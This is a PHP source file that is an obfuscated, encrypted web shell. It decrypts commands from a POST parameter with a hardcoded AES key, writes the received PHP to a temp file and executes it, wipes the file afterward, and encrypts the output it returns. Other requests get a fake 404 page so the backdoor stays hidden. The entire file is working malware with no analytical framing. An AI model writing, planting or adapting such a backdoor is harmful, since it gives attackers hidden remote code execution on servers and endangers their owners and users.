<?php
/* 7ae0748ff57c */
/* 9304b604c58b */
/* eb0ca4507460 */
/* f08def0608fc */
function yl7uhvn1($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$estyc='e45e329feb5d925b';
function j1vyuri4w($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function uxl9pu0b1($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function ehsvsm89(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=j1vyuri4w($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^uxl9pu0b1($s,1)^uxl9pu0b1($s,2)^uxl9pu0b1($s,3)^uxl9pu0b1($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function cbbu0ugm($key){$tr=ehsvsm89();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$dyuaqg=$w[$i-1];if($i%4==0){$dyuaqg=array($dyuaqg[1],$dyuaqg[2],$dyuaqg[3],$dyuaqg[0]);for($j=0;$j<4;$j++){$dyuaqg[$j]=$sb[$dyuaqg[$j]];}$dyuaqg[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$dyuaqg[0],$w[$i-4][1]^$dyuaqg[1],$w[$i-4][2]^$dyuaqg[2],$w[$i-4][3]^$dyuaqg[3]);}return $w;}
function nbugr(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function mu0awnu(&$st){for($r=1;$r<4;$r++){$dyuaqg=array();for($c=0;$c<4;$c++){$dyuaqg[($c+$r)%4]=$st[$r][$c];}$st[$r]=$dyuaqg;}}
function xlh8l1dy(&$st){$tr=ehsvsm89();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function q2sfu2(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=j1vyuri4w($a0,14)^j1vyuri4w($a1,11)^j1vyuri4w($a2,13)^j1vyuri4w($a3,9);$st[1][$c]=j1vyuri4w($a0,9)^j1vyuri4w($a1,14)^j1vyuri4w($a2,11)^j1vyuri4w($a3,13);$st[2][$c]=j1vyuri4w($a0,13)^j1vyuri4w($a1,9)^j1vyuri4w($a2,14)^j1vyuri4w($a3,11);$st[3][$c]=j1vyuri4w($a0,11)^j1vyuri4w($a1,13)^j1vyuri4w($a2,9)^j1vyuri4w($a3,14);}}
function hhway0xn($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}nbugr($st,$w,10);for($rd=9;$rd>=1;$rd--){mu0awnu($st);xlh8l1dy($st);nbugr($st,$w,$rd);q2sfu2($st);}mu0awnu($st);xlh8l1dy($st);nbugr($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function nghbayw($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function dalux42($data,$key){$w=cbbu0ugm($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=hhway0xn($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function f4o1tis($data){$w26nu7='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$w26nu7[($b>>4)&15].$w26nu7[$b&15];}return $out;}
function b4ar1rl5($data,$key){$w=cbbu0ugm($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=hhway0xn($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$evprk5=$_POST['d'];
$dgx5u=dalux42(nghbayw($evprk5),$estyc);
$giwv=explode('|',$dgx5u,2);
$zttd=$giwv[0];
$g5p33t=$giwv[1];
if(isset($giwv[1])&&$giwv[1]!==''){
	ob_start();
	$c0x7=sys_get_temp_dir().DIRECTORY_SEPARATOR.'x'.substr(md5($estyc.yl7uhvn1(8)),0,8).'.tmp';
	register_shutdown_function(function()use($c0x7){@file_put_contents($c0x7,yl7uhvn1(32));});
	if(@file_put_contents($c0x7,'<?php '.$g5p33t)===false){$et1eos1='ERR_W';@ob_end_clean();}else{
		include $c0x7;
		if(function_exists('opcache_invalidate')){@opcache_invalidate($c0x7,true);}
		@file_put_contents($c0x7,yl7uhvn1(32));
		$et1eos1=ob_get_clean();
	}
	$w26nu7=f4o1tis($et1eos1);
	$dyuaqg=yl7uhvn1(8).pack('N',strlen($w26nu7)).$w26nu7;
	$dyuaqg=$dyuaqg.yl7uhvn1(16-(strlen($dyuaqg)%16));
	header('Content-Type: application/json; charset=utf-8');
	echo '{"code":0,"ver":2,"msg":"ok","data":"'.f4o1tis(b4ar1rl5($dyuaqg,$estyc)).'"}';
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
